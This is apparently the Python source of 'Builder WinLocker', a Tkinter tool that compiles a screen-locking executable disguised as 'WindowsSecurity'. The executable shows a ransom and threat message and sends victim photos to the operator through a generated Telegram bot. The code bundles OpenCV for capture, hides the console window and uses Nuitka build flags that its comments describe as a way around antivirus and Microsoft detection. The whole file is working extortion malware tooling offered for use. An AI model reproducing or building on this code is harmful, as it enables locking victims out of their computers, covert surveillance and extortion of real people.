import hashlib
import json
import os
import shutil
import subprocess
import sys
import threading
import tkinter as tk
from tkinter import filedialog, messagebox
import webbrowser

HERE = os.path.dirname(os.path.abspath(__file__))
LOCKER = os.path.join(HERE, "locker.py")

BG = "#121212"
FG = "#e0e0e0"
LABEL_FG = "#cccccc"
INPUT_BG = "#121212"
INPUT_BORDER = "#333333"
BTN_BG = "#444444"

FONT_MAIN = ("Consolas", 10)
FONT_LABEL = ("Consolas", 10)
FONT_BTN = ("Consolas", 12, "bold")

def sha256(text: str) -> str:
    return hashlib.sha256(text.encode("utf-8")).hexdigest()

def safe_name(name: str) -> str:
    keep = "-_() "
    cleaned = "".join(c for c in name if c.isalnum() or c in keep).strip()
    return cleaned or "WindowsSecurity"

class BuilderApp:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("Builder WinLocker by Skylone_")
        self.root.geometry("1050x700")
        self.root.configure(bg=BG)
        
        try:
            icon_path = os.path.join(HERE, "img.png")
            if os.path.exists(icon_path):
                self.icon_img = tk.PhotoImage(file=icon_path)
                self.root.iconphoto(True, self.icon_img)
        except Exception:
            pass
        
        self.app_name = tk.StringVar(value="WindowsSecurity")
        self.title_text = tk.StringVar(value="Windows заблокирован")
        self.password = tk.StringVar(value="1337")
        self.attempt_delay = tk.StringVar(value="60")
        
        self.tg_token = tk.StringVar(value="0000000000000000000000000000000000000000000000")
        self.tg_chat = tk.StringVar(value="0000000000")
        
        self.logo_path = tk.StringVar(value="img.png")
        self.sound_path = tk.StringVar(value="sound.mp3")
        
        self._build_ui()
        self._center_window()

    def _center_window(self):
        self.root.update_idletasks()
        w = self.root.winfo_width()
        h = self.root.winfo_height()
        x = (self.root.winfo_screenwidth() // 2) - (w // 2)
        y = (self.root.winfo_screenheight() // 2) - (h // 2)
        self.root.geometry(f"{w}x{h}+{x}+{y}")

    def _bind_keys(self, widget):
        def paste(event):
            try: widget.event_generate("<<Paste>>")
            except tk.TclError: pass
            return "break"
        def copy(event):
            widget.event_generate("<<Copy>>")
            return "break"
        def select_all(event):
            widget.event_generate("<<SelectAll>>")
            return "break"

        widget.bind("<Control-v>", paste); widget.bind("<Control-V>", paste); widget.bind("<Control-м>", paste); widget.bind("<Control-М>", paste)
        widget.bind("<Control-c>", copy); widget.bind("<Control-C>", copy); widget.bind("<Control-с>", copy); widget.bind("<Control-С>", copy)
        widget.bind("<Control-a>", select_all); widget.bind("<Control-A>", select_all); widget.bind("<Control-ф>", select_all); widget.bind("<Control-Ф>", select_all)

    def _create_entry(self, parent, label_text, var):
        frame = tk.Frame(parent, bg=BG)
        frame.pack(fill="x", pady=(12, 0))
        
        tk.Label(frame, text=label_text, bg=BG, fg=LABEL_FG, font=FONT_LABEL).pack(anchor="w")
        
        entry = tk.Entry(frame, textvariable=var, bg=INPUT_BG, fg="#888", font=FONT_MAIN, 
                         relief="flat", highlightthickness=1, highlightbackground=INPUT_BORDER, 
                         highlightcolor="#666", insertbackground="white")
        entry.pack(fill="x", ipady=6, pady=(3, 0))
        self._bind_keys(entry)
        return entry

    def _create_file_entry(self, parent, label_text, var, filetypes):
        frame = tk.Frame(parent, bg=BG)
        frame.pack(fill="x", pady=(12, 0))
        
        tk.Label(frame, text=label_text, bg=BG, fg=LABEL_FG, font=FONT_LABEL).pack(anchor="w")
        
        row = tk.Frame(frame, bg=BG)
        row.pack(fill="x", pady=(3, 0))
        
        entry = tk.Entry(row, textvariable=var, bg=INPUT_BG, fg="#888", font=FONT_MAIN, 
                         relief="flat", highlightthickness=1, highlightbackground=INPUT_BORDER, 
                         highlightcolor="#666", insertbackground="white")
        entry.pack(side="left", fill="x", expand=True, ipady=6)
        self._bind_keys(entry)
        
        def pick():
            path = filedialog.askopenfilename(filetypes=filetypes)
            if path: var.set(path)
            
        btn = tk.Button(row, text="выбрать", command=pick, bg=BTN_BG, fg="white", relief="flat", 
                        font=FONT_LABEL, width=10, cursor="hand2",
                        highlightthickness=1, highlightbackground="#555")
        btn.pack(side="right", padx=(0, 0), ipady=5)

    def _build_ui(self):
        main_frame = tk.Frame(self.root, bg=BG)
        main_frame.pack(fill="both", expand=True, padx=40, pady=10)
        
        main_frame.columnconfigure(0, weight=1, uniform="col")
        main_frame.columnconfigure(1, weight=1, uniform="col")

        left_col = tk.Frame(main_frame, bg=BG)
        left_col.grid(row=0, column=0, sticky="nsew", padx=(0, 20))
        
        right_col = tk.Frame(main_frame, bg=BG)
        right_col.grid(row=0, column=1, sticky="nsew", padx=(20, 0))

        self._create_entry(left_col, "Название файла", self.app_name)
        self._create_entry(left_col, "Заголовок на экране блокировки:", self.title_text)
        self._create_entry(left_col, "Пароль для разблокировки:", self.password)
        self._create_entry(left_col, "Задержка после попытки (сек):", self.attempt_delay)
        self._create_entry(left_col, "Telegram Bot Token:", self.tg_token)
        self._create_entry(left_col, "Telegram ID:", self.tg_chat)

        msg_frame = tk.Frame(right_col, bg=BG)
        msg_frame.pack(fill="x", pady=(12, 0))
        tk.Label(msg_frame, text="Текст сообщения:", bg=BG, fg=LABEL_FG, font=FONT_LABEL).pack(anchor="w")
        
        self.threat_text_widget = tk.Text(msg_frame, height=15.49, bg=INPUT_BG, fg="#888", font=FONT_MAIN,
                                          relief="flat", highlightthickness=1, highlightbackground=INPUT_BORDER,
                                          highlightcolor="#666", insertbackground="white", wrap="word")
        self.threat_text_widget.pack(fill="x", pady=(3, 0))
        self._bind_keys(self.threat_text_widget)
        self.threat_text_widget.insert("1.0", "Упс! Вы подверглись хакерской атаке и теперь Ваш компьютер заблокирован, а все имеющиеся диски и файлы на них зашифрованы хакерской группировкой. Любые действия, связанные с попыткой наебать систему нанесут непоправимый вред Вашему компьютеру и приведут к потере всех важных файлов без возможности восстановления.\nПри попытке снять блокировку все ваши данные будут выгружены в сеть и будет подана рекурсивная нагрузка на ваш процессор, что приведет к его неисправности. У вас есть 48 часов с момента запуска чтобы ввести код.")

        self._create_file_entry(right_col, "Иконка для .exe:", self.logo_path, [("Изображения", "*.png *.jpg *.jpeg *.ico")])
        self._create_file_entry(right_col, "Звук при запуске:", self.sound_path, [("Аудио", "*.mp3 *.wav")])

        bottom_frame = tk.Frame(self.root, bg=BG)
        bottom_frame.pack(side="bottom", fill="x", padx=40, pady=20)
        
        btn_container = tk.Frame(bottom_frame, bg=BG)
        btn_container.pack(expand=True)
        
        self.build_btn = tk.Button(btn_container, text="СОБРАТЬ .EXE", command=self._build_clicked,
                                   bg=BTN_BG, fg="#fff", activebackground="#555555",
                                   activeforeground="white", relief="flat", cursor="hand2",
                                   font=FONT_BTN, padx=60, pady=12)
        self.build_btn.pack()

        footer = tk.Frame(bottom_frame, bg=BG)
        footer.pack(fill="x", side="bottom", pady=(25, 0))
        
        github_lbl = tk.Label(footer, text="GitHub", bg=BG, fg="#666", font=FONT_MAIN, cursor="hand2")
        github_lbl.pack(side="left")
        github_lbl.bind("<Button-1>", lambda e: webbrowser.open_new_tab("https://github.com/zxc-skylone/winlocker"))
        github_lbl.bind("<Enter>", lambda e: github_lbl.config(fg="#ffffff"))
        github_lbl.bind("<Leave>", lambda e: github_lbl.config(fg="#666666"))
        
        tk.Label(footer, text="V2.1", bg=BG, fg="#666", font=FONT_MAIN).pack(side="right")
        
        self.status = tk.Label(footer, text="", fg="#9ca3af", bg=BG, font=("Segoe UI", 9))
        self.status.pack(side="left", padx=20)

    def _set_status(self, text, color="#9ca3af"):
        self.status.config(text=text, fg=color)
        self.root.update_idletasks()

    def _build_clicked(self):
        if not os.path.exists(LOCKER):
            messagebox.showerror("Ошибка", "Не найден locker.py рядом с билдером")
            return
        self.build_btn.config(state="disabled")
        threading.Thread(target=self._build, daemon=True).start()

    def _build(self):
        log_path = os.path.join(HERE, "build_error.log")
        if os.path.exists(log_path): os.remove(log_path)

        try:
            name = safe_name(self.app_name.get())
            logo_src = self.logo_path.get().strip()
            sound_src = self.sound_path.get().strip()
            work = os.path.join(HERE, "_build")
            if os.path.exists(work):
                shutil.rmtree(work)
            os.makedirs(work, exist_ok=True)

            shutil.copy2(LOCKER, os.path.join(work, "locker.py"))

            chat_val = self.tg_chat.get().strip()
            
            snd_name = ""
            add_data = []
            
            if os.path.exists(sound_src):
                snd_name = os.path.basename(sound_src)
                shutil.copy2(sound_src, os.path.join(work, snd_name))
                add_data.append(f"--include-data-file={snd_name}={snd_name}")

            cfg = {
                "title": self.title_text.get() or "Windows заблокирован",
                "password_hash": sha256(self.password.get()),
                "attempt_delay_seconds": int(float(self.attempt_delay.get() or 60)),
                "threat_text": self.threat_text_widget.get("1.0", tk.END).strip(),
                "tg_token": self.tg_token.get().strip(),
                "tg_chat": chat_val,
                "sound_file": snd_name
            }
            cfg_path = os.path.join(work, "lock_config.json")
            with open(cfg_path, "w", encoding="utf-8") as f:
                json.dump(cfg, f, ensure_ascii=False, indent=2)
            add_data.append("--include-data-file=lock_config.json=lock_config.json")

            img_src = os.path.join(HERE, "img.png")
            if os.path.exists(img_src):
                shutil.copy2(img_src, os.path.join(work, "img.png"))
                add_data.append("--include-data-file=img.png=img.png")
            elif os.path.exists(logo_src):
                shutil.copy2(logo_src, os.path.join(work, "img.png"))
                add_data.append("--include-data-file=img.png=img.png")

            self._set_status("Генерация файлов бота...")
            bot_dir = os.path.join(HERE, "dist", f"{name}_bot")
            os.makedirs(bot_dir, exist_ok=True)

            bot_code = f'''import telebot
import os

BOT_TOKEN = "{self.tg_token.get().strip()}"
MY_CHAT_ID = {chat_val}

bot = telebot.TeleBot(BOT_TOKEN)
bot.delete_webhook(drop_pending_updates=True)

@bot.message_handler(commands=['start'])
def send_welcome(message):
    if message.chat.id != MY_CHAT_ID: return
    bot.reply_to(message, "✅ Бот-приемник запущен! Ожидаю фото.")

@bot.message_handler(content_types=['photo'])
def handle_photo(message):
    if message.chat.id != MY_CHAT_ID: return
    bot.reply_to(message, "📸 Получил фото! Сохраняю...")
    file_info = bot.get_file(message.photo[-1].file_id)
    downloaded_file = bot.download_file(file_info.file_path)
    filename = f"victim_{{message.date}}.jpg"
    with open(filename, 'wb') as new_file:
        new_file.write(downloaded_file)
    bot.reply_to(message, f"💾 Фото сохранено: {{filename}}")

if __name__ == '__main__':
    print("[+] Бот запущен...")
    bot.infinity_polling()
'''
            with open(os.path.join(bot_dir, "bot.py"), "w", encoding="utf-8") as f:
                f.write(bot_code)

            bot_bat = '''@echo off
echo [1/2] Установка библиотеки...
py -m pip install pyTelegramBotAPI
echo [2/2] Запуск бота...
py bot.py
pause
'''
            with open(os.path.join(bot_dir, "start_bot.bat"), "w", encoding="utf-8") as f:
                f.write(bot_bat)

            icon_arg = []
            if logo_src and os.path.exists(logo_src):
                ico_path = self._make_icon(logo_src, work)
                if ico_path: icon_arg = [f"--windows-icon-from-ico={ico_path}"]

            self._set_status("Установка Nuitka, OpenCV...")
            # Убрали requests из установки, так как теперь используем встроенный urllib
            subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "nuitka", "zstandard", "ordered-set", "opencv-python-headless"], check=True)

            self._set_status("Компиляция C++ (обход антивируса)...")
            
            cmd = [
                sys.executable, "-m", "nuitka",
                "--onefile",
                "--onefile-no-compression", # КЛЮЧЕВОЙ ФЛАГ ДЛЯ ОБХОДА MICROSOFT
                "--windows-console-mode=disable",
                "--enable-plugin=tk-inter",
                "--assume-yes-for-downloads",
                f"--output-dir={os.path.join(HERE, 'dist')}",
                f"--output-filename={name}.exe",
                "--remove-output",
                "--include-package=cv2"
            ]
            
            cmd += add_data
            cmd += icon_arg
            cmd.append("locker.py")

            with open(log_path, "w", encoding="utf-8") as log_file:
                process = subprocess.Popen(cmd, cwd=work, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, creationflags=0x08000000)
                for line in process.stdout:
                    log_file.write(line)
                    if "FATAL" in line:
                        self._set_status(f"Критическая ошибка компилятора...", "#f87171")
                process.wait()

            if process.returncode != 0:
                raise Exception(f"Ошибка сборки. Читай build_error.log")

            out = os.path.join(HERE, "dist", name + ".exe")
            if os.path.exists(out):
                self._set_status(f"Готово! Файл: {out}", "#34d399")
                messagebox.showinfo("Готово", f"EXE собран: {out}")
            else:
                raise Exception("EXE не найден.")

        except Exception as e:
            self._set_status(f"Ошибка: {e}", "#f87171")
            messagebox.showerror("Ошибка", f"Сборка не удалась:\n{e}")
        finally:
            self.build_btn.config(state="normal")

    def _make_icon(self, src, work):
        try:
            from PIL import Image
            img = Image.open(src).convert("RGBA")
            ico_path = os.path.join(work, "app.ico")
            img.save(ico_path, format="ICO", sizes=[(16, 16), (32, 32), (48, 48), (64, 64), (128, 128), (256, 256)])
            return ico_path
        except: return None

    def run(self):
        self.root.mainloop()

if __name__ == "__main__":
    BuilderApp().run()
